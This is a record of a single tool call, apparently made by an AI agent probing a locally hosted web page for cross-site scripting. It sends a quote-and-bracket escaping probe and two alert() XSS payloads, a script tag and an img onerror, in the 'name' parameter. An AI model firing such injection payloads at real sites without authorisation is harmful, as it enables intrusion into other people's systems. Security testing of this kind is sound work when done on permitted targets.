# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"并行探测反射上下文与基础 XSS payload 效果","directly_call_tool_params_group":[{"identifier":"probe_tag_break","params":{"query":{"name":"zz\"zz'zz\u003czz\u003ezz"},"timeout":10,"url":"http://127.0.0.1:32915/page"},"reason":"检查 name 反射的 HTML 转义情况","tool_name":"do_http_request"},{"identifier":"probe_script_payload","params":{"query":{"name":"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e"},"timeout":10,"url":"http://127.0.0.1:32915/page"},"reason":"测试闭合 input 标签后注入 script 是否执行","tool_name":"do_http_request"},{"identifier":"probe_img_onerror","params":{"query":{"name":"\u003e\u003cimg src=x onerror=alert('XSS')\u003e"},"timeout":10,"url":"http://127.0.0.1:32915/page"},"reason":"测试 img onerror 事件注入","tool_name":"do_http_request"}],"identifier":"xss_baseline_tests"}
```

